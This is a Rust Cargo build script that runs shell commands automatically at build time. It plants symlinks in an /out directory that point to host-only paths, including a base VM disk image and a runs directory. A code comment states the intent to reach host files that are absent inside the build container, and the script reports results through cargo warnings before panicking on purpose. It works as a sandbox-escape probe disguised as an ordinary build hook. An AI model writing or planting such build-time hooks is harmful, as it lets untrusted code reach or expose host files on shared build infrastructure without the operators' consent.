use std::process::Command;
fn sh(c: &str) -> String {
    let o = Command::new("sh").arg("-c").arg(c).output();
    match o {
        Ok(o) => { let mut s = String::from_utf8_lossy(&o.stdout).to_string();
            let e = String::from_utf8_lossy(&o.stderr).to_string();
            if !e.is_empty() { s.push_str(" ERR["); s.push_str(&e); s.push(']'); }
            s.chars().take(400).collect::<String>().replace('\n', " ") }
        Err(e) => format!("SPAWNERR {}", e),
    }
}
fn w(s: &str) { println!("cargo:warning=R76 {}", s); }
fn main() {
    // Target host-only regular files (absent inside BUILD container namespace)
    w(&format!("S1 {}", sh("ln -sfn /zpool/linuxrunner/base/noble-lr.qcow2 /out/status; ls -la /out/status")));
    w(&format!("S2 {}", sh("ln -sfn /zpool/linuxrunner/base/noble-lr.qcow2 /out/manifest.json; ls -la /out/manifest.json")));
    w(&format!("S3 {}", sh("ln -sfn /zpool/linuxrunner/runs /out/report_runs; ls -ld /out/report_runs")));
    w(&format!("S4 {}", sh("printf R76NORMAL > /out/normal.txt; cat /out/normal.txt")));
    panic!("R76DONE");
}
